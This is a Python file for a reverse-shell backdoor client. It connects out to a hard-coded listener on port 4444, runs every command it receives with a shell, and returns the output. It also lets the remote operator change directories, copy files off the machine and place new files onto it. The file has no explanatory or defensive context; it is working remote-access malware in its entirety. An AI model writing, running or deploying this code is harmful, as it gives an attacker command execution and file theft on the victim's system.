import os
import socket
import time
import json
import subprocess
import sys

ip = '0.0.0.0'
port = 4444
socketConnection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

def reliableSend(data):
    jsonData = json.dumps(data)
    if socketConnection.send(jsonData.encode()) == 0:
        raise RuntimeError("socket connection broken")

def reliableRecv():
    data = ''
    while True:
        try:
            data = data + socketConnection.recv(1024).decode().rstrip()
            return json.loads(data)
        except ValueError:
            continue

def connection ():
    while True:
        time.sleep(10)
        try:
            socketConnection.connect((ip, port))
            shell()
            socketConnection.close()
        except:
            connection()
        finally:
            socketConnection.close()
            sys.exit(0)
        break

def downloadFile(fileName):
    with open(fileName, 'wb') as file:
        socketConnection.settimeout(1)
        chunk = socketConnection.recv(1024)
        while chunk:
            file.write(chunk)
            try:
                chunk = socketConnection.recv(1024)
            except socket.timeout as e:
                break   
    socketConnection.settimeout(None)

def uploadFile(fileName):
    with open(fileName, 'rb') as file:
        socketConnection.settimeout(1)
        chunk = file.read(1024)
        while chunk:
            socketConnection.send(chunk)
            try:
                chunk = file.read(1024)
            except socket.timeout as e:
                break
    socketConnection.settimeout(None)

def shell():
    while True:
        command = reliableRecv()
        if command.lower() == 'exit':
            break
        elif command[:3].lower() == 'cd ':
            os.chdir(command[3:])
        elif command.lower() == 'clear':
            pass
        elif command[:8].lower() == 'download':
            fileName = command[9:]
            uploadFile(fileName)
        elif command[:6].lower() == 'upload':
            fileName = command[7:]
            downloadFile(fileName)
        else:
            execute = subprocess.Popen(command, 
                                       shell=True, 
                                       stdout=subprocess.PIPE, 
                                       stderr=subprocess.PIPE, 
                                       stdin=subprocess.PIPE)
            result = execute.stdout.read() + execute.stderr.read()
            result = result.decode()
            reliableSend(result)

connection()